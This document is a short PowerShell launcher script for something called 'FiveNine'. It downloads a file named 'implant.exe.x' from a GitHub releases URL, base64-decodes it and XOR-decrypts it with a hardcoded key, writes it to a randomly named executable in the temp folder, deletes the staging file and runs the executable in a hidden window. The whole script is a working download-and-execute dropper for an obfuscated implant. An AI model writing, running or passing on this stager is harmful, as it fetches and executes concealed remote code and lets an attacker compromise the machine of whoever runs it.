# FiveNine Windows launcher (packed): downloads implant.exe.x, unpacks in memory, runs hidden
$b='https://github.com/ezzwtwink-lang/fivenine-dist/releases/latest/download'
$x=Join-Path $env:TEMP ('wu_' + [guid]::NewGuid().ToString('N') + '.b64')
$p=Join-Path $env:TEMP ('wu_' + [guid]::NewGuid().ToString('N') + '.exe')
curl.exe -fsSL ($b + '/implant.exe.x') -o $x --max-time 180
$d=[Convert]::FromBase64String((Get-Content -Raw $x))
$k=[Security.Cryptography.SHA256]::Create().ComputeHash([Text.Encoding]::UTF8.GetBytes('fn-dist-7f3a91c2e8b64d05'))
for($i=0;$i -lt $d.Length;$i++){ $d[$i]=$d[$i] -bxor $k[$i%32] }
[IO.File]::WriteAllBytes($p,$d)
Remove-Item $x -Force -ErrorAction SilentlyContinue
Start-Process -FilePath $p -WindowStyle Hidden
